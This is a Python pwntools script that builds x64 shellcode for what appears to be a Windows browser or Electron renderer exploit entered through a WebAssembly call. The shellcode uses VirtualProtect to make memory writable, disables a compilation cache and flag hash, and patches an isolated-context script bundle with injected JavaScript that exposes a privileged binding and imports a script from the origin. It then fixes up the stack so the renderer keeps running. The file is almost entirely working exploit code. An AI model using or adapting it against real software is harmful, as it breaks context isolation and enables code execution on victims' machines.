from pwn import *
context.arch = "amd64"


FLAGS_BASE = 0xbae8000
compilation_cache = FLAGS_BASE + 0x535
VPROT_IAT = 0xBA78910
#the write doesnt start at the string first characater
#it starts after the comment /* == +0x02
isolated_script_bundle = 0x9f05af0 + 0x02 
FLAG_HASH = 0xbbb0ee8

sc_patch_bundle_base= f'''
//int3
sub rsp, 0x68

//store app_base at r15
//rbx == the backing_store array address
//the app base was saved in javascript const APP_BASE_OFFSET = 0x250n , now read it back
mov r15, [rbx - 0xB0]


// PATCH FLAGS
// rcx = flags page base
lea rcx, [r15 + {hex(FLAGS_BASE)}]
// rdx = size covering both flag offsets
mov rdx, 0x800
// r8 = PAGE_READWRITE
mov r8d, 4
// r9 = scratch address for lpflOldProtect output
lea r9, [rsp+0x20]
// rax = VirtualProtect IAT slot
mov eax, {hex(VPROT_IAT)}
add rax, r15
// call VirtualProtect
call qword ptr [rax]
// zero compilation_cache
mov byte ptr [r15 + {hex(compilation_cache)}], 0


//Patch flag hash to ensure new flags and prevent loading isolated bundle from cache
// app_base into rax
mov rax, r15
// add RVA to reach flag_hash
add rax, {hex(FLAG_HASH)}
// zero the flag hash
mov qword ptr [rax], 0


// PATCH SCRIPT IN ISOLATED CONTEXT
// rbx = r15 + isolated_script_bundle
mov eax, {hex(isolated_script_bundle)}
add rax, r15
mov rcx, rax

// VirtualProtect(rbx, 0x30000, PAGE_READWRITE=4, rsp+0x20)
//mov rcx, rbx
mov edx, 0x30000
mov r8d, 4
lea r9, [rsp+0x20]
mov eax, {hex(VPROT_IAT)}
add rax, r15
call qword ptr [rax]

// load write target into rdi
mov edi, {hex(isolated_script_bundle)}
add rdi, r15

// write "*/window.zz=binding;import(`${{location.origin}}/asd.js`);/*" at rdi
// */wi
mov eax, 0x69772F2A
mov [rdi], eax
// ndow
mov eax, 0x776F646E
mov [rdi+0x4], eax
// .zz=
mov eax, 0x3D7A7A2E
mov [rdi+0x8], eax
// bind
mov eax, 0x646E6962
mov [rdi+0xC], eax
// ing;
mov eax, 0x3B676E69
mov [rdi+0x10], eax
// impo
mov eax, 0x6F706D69
mov [rdi+0x14], eax
// rt(`
mov eax, 0x60287472
mov [rdi+0x18], eax
// ${{lo
mov eax, 0x6F6C7B24
mov [rdi+0x1C], eax
// cati
mov eax, 0x69746163
mov [rdi+0x20], eax
// on.o
mov eax, 0x6F2E6E6F
mov [rdi+0x24], eax
// rigi
mov eax, 0x69676972
mov [rdi+0x28], eax
// n}}/a
mov eax, 0x612F7D6E
mov [rdi+0x2C], eax
// sd.j
mov eax, 0x6A2E6473
mov [rdi+0x30], eax
// s`);
mov eax, 0x3B296073
mov [rdi+0x34], eax
// /*
mov eax, 0x20202A2F
mov [rdi+0x38], eax



//PATCH RET TO AVOID RENDERER CRASH
//fix stack to the state expected after the original ret address of the wasm call
//avoid renderer is obligatory so the patched bundle can execute on navigation
//r8 = 0  -> lea rsp,[rsp+0] is a no-op
xor r8d, r8d
//r8 source = 0  -> lea rsp,[rsp+0] no-op
mov dword ptr [rbp-0x110], 0   
//compare bound = 0  -> 0 < 0 is false, jl not taken
mov dword ptr [rbp-0x108], 0     
add rsp, 0x38
add rsp, 0x68
ret
'''




def packshellcode(sc):
    ret = []
    cur = b""
    
    for line in sc.splitlines():
        if not line.strip():
            continue
        if line.strip().startswith('//'):
            continue
        k = asm(line)
        cur += k
        #print(cur)

    return cur


SC = packshellcode(sc_patch_bundle_base)
#print(SC)


# as a plain list of ints
arr = list(SC)
#print(arr)              # [204, 144, 144, 204]

# as a list of hex strings, C-style
hexarr = [hex(b) for b in SC]
print(hexarr)            # ['0xcc', '0x90', '0x90', '0xcc']

# as a comma-joined string you can paste into C
c_style = ", ".join(f"0x{b:02x}" for b in SC)
#print("{" + c_style + "}")   # {0xcc, 0x90, 0x90, 0xcc}